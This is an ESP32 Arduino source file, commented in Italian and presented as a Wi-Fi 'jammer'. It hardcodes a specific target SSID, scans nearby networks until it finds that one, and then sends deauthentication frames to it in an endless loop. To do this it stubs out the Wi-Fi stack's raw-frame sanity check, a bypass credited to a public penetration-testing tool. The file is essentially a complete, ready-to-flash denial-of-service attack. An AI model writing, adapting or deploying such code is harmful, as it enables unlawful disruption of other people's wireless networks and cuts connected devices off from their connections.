/*
================================================================================
ESP32 Wi-Fi Jammer (with Diagnostics)
Targets a specific SSID and disrupts its connection.
Created by Jules for testing purposes.
================================================================================
*/

#include "WiFi.h"
#include "esp_wifi.h"
#include "esp_log.h"
#include "esp_err.h"
#include "string.h"
#include <Adafruit_GFX.h>
#include <Adafruit_ST7789.h>
#include <SPI.h>

// ================================================================================
// CONFIGURAZIONE
// ================================================================================
const char* WIFI_SSID = "SKYWIFI_JXEFE";
#define LED_PIN 2 // Pin del LED blu integrato sulla maggior parte delle schede ESP32

// Configurazione Display
#define TFT_CS 15
#define TFT_DC 2
#define TFT_RST 4

Adafruit_ST7789 tft = Adafruit_ST7789(TFT_CS, TFT_DC, TFT_RST);

// ================================================================================
// WSL BYPASSER IMPLEMENTATION
// (from https://github.com/risinek/esp32-wifi-penetration-tool)
// ================================================================================

// Deauthentication frame template
static const uint8_t deauth_frame_default[] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xf0, 0xff, 0x02, 0x00
};

// This function is the key to bypassing the Wi-Fi stack's restrictions.
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3){
    return 0;
}

void wsl_bypasser_send_raw_frame(const uint8_t *frame_buffer, int size){
    esp_wifi_80211_tx(WIFI_IF_STA, frame_buffer, size, false);
}

void wsl_bypasser_send_deauth_frame(const wifi_ap_record_t *ap_record){
    uint8_t deauth_frame[sizeof(deauth_frame_default)];
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap_record->bssid, 6);
    memcpy(&deauth_frame[16], ap_record->bssid, 6);

    wsl_bypasser_send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
}

// ================================================================================
// VARIABILI GLOBALI
// ================================================================================
wifi_ap_record_t target_ap;
bool target_locked = false;

// ================================================================================
// FUNZIONI DI VISUALIZZAZIONE
// ================================================================================
void displaySearching() {
  tft.fillScreen(ST77XX_BLACK);
  tft.setTextSize(3);
  tft.setTextColor(ST77XX_ORANGE);
  tft.setCursor(20, 100);
  tft.println("Ricerca di");
  tft.setCursor(20, 140);
  tft.println("SKYWIFI...");
}

void displayAttacking() {
  tft.fillScreen(ST77XX_BLACK);
  tft.setTextSize(3);
  tft.setTextColor(ST77XX_RED);
  tft.setCursor(20, 100);
  tft.println("Connesso e");
  tft.setCursor(20, 140);
  tft.println("in attacco!");
}

// ================================================================================
// FUNZIONI PRINCIPALI
// ================================================================================
void scanAndFindTarget() {
  Serial.println("DIAG: Inizio della scansione...");
  digitalWrite(LED_PIN, LOW); // LED spento all'inizio della scansione
  int n = WiFi.scanNetworks();

  if (n == 0) {
    Serial.println("DIAG: Nessuna rete trovata.");
  } else {
    Serial.print("DIAG: ");
    Serial.print(n);
    Serial.println(" reti trovate.");
    for (int i = 0; i < n; ++i) {
      // Lampeggio lento durante la scansione
      digitalWrite(LED_PIN, HIGH);
      delay(50);
      digitalWrite(LED_PIN, LOW);
      delay(450);
      Serial.print("  - Trovata rete: ");
      Serial.println(WiFi.SSID(i));

      if (strcmp(WIFI_SSID, WiFi.SSID(i).c_str()) == 0) {
        Serial.println("***********************************");
        Serial.println("DIAG: Rete target TROVATA!");
        Serial.print("  - BSSID: ");
        Serial.println(WiFi.BSSIDstr(i));
        Serial.print("  - Canale: ");
        Serial.println(WiFi.channel(i));
        Serial.println("***********************************");

        target_ap.rssi = WiFi.RSSI(i);
        target_ap.authmode = WiFi.encryptionType(i);
        target_ap.primary = WiFi.channel(i);
        memcpy(target_ap.bssid, WiFi.BSSID(i), 6);

        target_locked = true;
        digitalWrite(LED_PIN, HIGH); // LED acceso fisso quando il target è bloccato
        return;
      }
    }
  }
  Serial.println("DIAG: Rete target non trovata in questa scansione.");
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  Serial.begin(115200);
  Serial.println("\nDIAG: Avvio jammer ESP32...");

  tft.init(170, 320);
  tft.setRotation(2);
  tft.fillScreen(ST77XX_BLACK);
  tft.setTextSize(2);
  tft.setTextColor(ST77XX_WHITE);
  tft.setCursor(20, 20);
  tft.println("Jules Wi-Fi Jammer");

  Serial.println("DIAG: Configurazione Wi-Fi in modalità STA...");
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  Serial.println("DIAG: Inizializzazione stack Wi-Fi ESP-IDF...");
  wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
  esp_wifi_init(&cfg);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
  Serial.println("DIAG: Stack Wi-Fi avviato.");

  scanAndFindTarget();

  if (target_locked) {
    displayAttacking();
    Serial.print("DIAG: Impostazione del canale Wi-Fi su: ");
    Serial.println(target_ap.primary);
    esp_err_t result = esp_wifi_set_channel(target_ap.primary, WIFI_SECOND_CHAN_NONE);
    if (result == ESP_OK) {
        Serial.println("DIAG: Canale Wi-Fi impostato con successo.");
    } else {
        Serial.print("DIAG: ERRORE nell'impostazione del canale: ");
        Serial.println(esp_err_to_name(result));
    }
  } else {
    displaySearching();
    Serial.println("DIAG: Target non bloccato dopo la prima scansione.");
  }
}

void loop() {
  if (target_locked) {
    // Lampeggio veloce durante l'attacco
    digitalWrite(LED_PIN, !digitalRead(LED_PIN));
    delay(100);

    // Serial.println("DIAG: Invio pacchetto di deautenticazione..."); // Commentato per non intasare il log
    wsl_bypasser_send_deauth_frame(&target_ap);
  } else {
    displaySearching();
    Serial.println("DIAG: Target non bloccato. Nuova scansione in corso...");
    scanAndFindTarget();
    if (target_locked) {
      displayAttacking();
    }
    delay(5000);
  }
}
